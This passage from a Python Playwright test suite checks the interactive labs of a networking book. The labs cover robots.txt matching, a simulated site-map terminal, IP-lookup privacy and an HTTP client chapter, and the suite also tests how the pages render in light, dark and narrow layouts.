    expect(has(l.locator('.hc-test'), 'May fetch', 'User-agent: Googlebot', 'No rule matches'), 'hcmap: a named group replaces the * group')
    chip(l.locator('.hc-test'), 'BadBot')
    path.fill('/anything')
    expect(has(l.locator('.hc-test'), 'Should not fetch', 'Disallow: /'), 'hcmap: BadBot is blocked everywhere')
    chip(l.locator('.hc-test'), 'SomeOtherBot')
    path.fill('/cart')
    expect(has(l.locator('.hc-test'), 'Should not fetch', 'User-agent: *'), 'hcmap: an unnamed crawler falls back to the * group')
    chip(l.locator('.hc-test'), 'iTERMiNAL')
    rows = {r.locator('th').first.inner_text().strip(): txt(r) for r in l.locator('.hc-test tbody tr').all()}
    expect('blocked' in rows['/data/prices.json'].lower() and 'allowed' in rows['/products/boots'].lower() and 'blocked' in rows['/search?q=boots'].lower(), 'hcmap: the table applies * and $ patterns and the query string')
    # edit the robots file: the table follows at once, the map only after refresh
    chip(l, 'robots.txt')
    ta = l.locator('textarea[data-robots]')
    ta.fill(ta.input_value().replace('Disallow: /cart\n', ''))
    rows = {r.locator('th').first.inner_text().strip(): txt(r) for r in l.locator('.hc-test tbody tr').all()}
    expect('allowed' in rows['/cart'].lower(), 'hcmap: removing a Disallow line changes the table at once')
    run('ls -l')
    expect(has(term, 'cart'), 'hcmap: the map you already built has not changed')
    run('refresh')
    run('ls -l /')
    t = term.inner_text().split('shop.example:/ $ ls -l /')[-1]
    expect('cart' not in t and 'about' in t, 'hcmap: after refresh the map is built from the edited file')
    run('frobnicate')
    expect(has(term, 'frobnicate: no such command'), 'hcmap: an unknown command says so')
    cmd.fill('ls -l')
    cmd.press('ArrowUp')
    expect(cmd.input_value() == 'frobnicate', 'hcmap: the up arrow recalls an earlier line')
    # the quick buttons run commands too
    l.get_by_role('button', name='open shop.example', exact=True).click()
    expect(has(term, 'mapped'), 'hcmap: the buttons run commands')


def who_lab(pg):
    l = lab(pg, 'hcwho')
    expect(has(l, 'Address stays on your Mac', 'Nobody: nothing is asked'), 'hcwho: with lookups disabled nothing is asked')
    chip(l, 'IPinfo Lite')
    expect(has(l, 'Address leaves your Mac', 'api.ipinfo.io', 'token', 'ASN'), 'hcwho: IPinfo is sent the address and sees the token')
    chip(l, 'Local MMDB')
    expect(has(l, 'Address stays on your Mac', 'read on this Mac', 'City'), 'hcwho: local files send nothing')
    chip(l, 'RIR files (local)')
    expect(has(l, 'Address stays on your Mac', '45 MB', 'registered in'), 'hcwho: the registry files are downloaded once and sent nothing')
    chip(l, 'DNS (Team Cymru)')
    expect(has(l, 'Address leaves your Mac', 'And the address', 'Team Cymru'), 'hcwho: Team Cymru gets the address through your resolver')
    chip(l, 'A private one (192.168.1.20)')
    expect(has(l, 'Address stays on your Mac', 'never sent anywhere', 'Nothing to look up'), 'hcwho: a private address is never sent')
    chip(l, 'A public address (8.8.8.8)')
    l.locator('input[data-typed]').uncheck()
    expect(has(l, 'reverse-name question') and lack(l, 'The name shop.example'), 'hcwho: without a typed name, only the reverse question goes to the resolver')
    expect(has(l, 'Never sent to a provider'), 'hcwho: the typed name is never sent to a provider')


def chapter_checks(pg):
    open_chapter(pg)
    r = pg.evaluate('''() => {
      const lit = [...document.querySelectorAll('.cb.file .cp[data-literal]')];
      return { chips: document.querySelectorAll('.ph').length, files: [...document.querySelectorAll('.cb.file .bar span')].map(s => s.textContent),
               copies: lit.map(b => b.getAttribute('data-copy')), shown: [...document.querySelectorAll('.cb.file pre')].map(p => p.textContent) } }''')
    expect(r['chips'] == 0, 'chapter: no {{name}} in the text turned into a placeholder chip (%d)' % r['chips'])
    expect('orders.http' in r['files'] and 'http-client.env.json' in r['files'], 'chapter: the .http file and the environment file are shown as files')
    expect(any('{{baseUrl}}' in c and '{{login.response.body.$.token}}' in c for c in r['copies']), 'chapter: the Copy button of a .http file keeps its {{braces}}')
    expect(any('{{baseUrl}}/orders' in s for s in r['shown']), 'chapter: and so does what is drawn')
    ids = pg.evaluate('''() => { const c = window.__BOOK.chapters.find(c => c.id === 'httpclient'); return { part: c.part, file: c.file, ex: c.blocks.filter(b => b.t === 'exercise').map(b => b.id), cp: c.blocks.filter(b => b.t === 'checkpoint').length } }''')
    expect(ids['part'] == 'proj' and ids['file'] == '43p-2a-httpclient.gm', 'chapter: it is in the Projects part, after Nmap')
    expect(len(ids['ex']) == 9 and ids['cp'] == 1, 'chapter: nine exercises and a checkpoint')
    order = pg.evaluate("window.__BOOK.chapters.filter(c => c.part === 'proj').sort((a, b) => a.file < b.file ? -1 : 1).map(c => c.id)")
    expect(order.index('nmap') + 1 == order.index('httpclient') and order.index('httpclient') + 1 == order.index('defend'), 'chapter: the Projects order is Wireshark, Nmap, HTTP client, Defending %s' % order)


def page_checks(p):
    for theme in ('light', 'dark'):
        pg = p.new_page(viewport={'width': 1000, 'height': 900})
        errs = []
        pg.on('pageerror', lambda e: errs.append(str(e)))
        pg.on('console', lambda m: errs.append(m.text) if m.type == 'error' else None)
        open_chapter(pg)
        pg.evaluate("t => { document.documentElement.setAttribute('data-theme', t) }", theme)
        pg.wait_for_timeout(200)
        n = pg.locator('.wmount .wg').count()
        small = pg.evaluate('''() => [...document.querySelectorAll('.wmount .wg')].filter(w => { const r = w.getBoundingClientRect(); return r.width < 100 }).length''')
        expect(n == 5 and small == 0, 'all five labs render in the %s theme' % theme)
        low = pg.evaluate('''() => { const out = []; document.querySelectorAll('.wmount .wg .hc-verdict, .wmount .wg .hc-notes li, .wmount .wg .hc-card').forEach(e => { const c = getComputedStyle(e); if (c.color === c.backgroundColor) out.push(e.className) }); return out }''')
        expect(not low, 'text is not the colour of its background in the %s theme' % theme)
        expect(not errs, 'no console errors in the %s theme: %s' % (theme, errs[:2]))
        pg.close()
    pg = p.new_page(viewport={'width': 390, 'height': 800})
    open_chapter(pg)
    over = pg.evaluate('''() => {
      const W = window.innerWidth, bad = [];
      document.querySelectorAll('.wmount .wg').forEach(w => {
        const r = w.getBoundingClientRect();
        if (r.right > W + 1 || r.left < -1) bad.push(w.querySelector('h4').textContent);
      });
      return {bad: bad, page: document.documentElement.scrollWidth - W};
    }''')
    expect(not over['bad'] and over['page'] <= 1, 'nothing overflows a 390px screen (labs: %s, page: %spx)' % (over['bad'], over['page']))
    pg.close()


TESTS = [addresses, robots, templates, headers, site_files, policy_lab, resolve_lab, headers_lab, map_lab, who_lab, chapter_checks]

with sync_playwright() as p:
    b = p.chromium.launch()
    for t in TESTS:
        pg = b.new_page(viewport={'width': 1000, 'height': 900})
        errs = []
        pg.on('pageerror', lambda e: errs.append(str(e)))
        try:
            t(pg)
        except Exception as e:   # one failing lab must not hide the others
            expect(False, '%s raised %s' % (t.__name__, str(e).split('\n')[0][:300]))
        expect(not errs, '%s: no page errors %s' % (t.__name__, errs[:1]))
        pg.close()
    page_checks(b)
    b.close()
print('\nproblems:', len(problems))
sys.exit(1 if problems else 0)
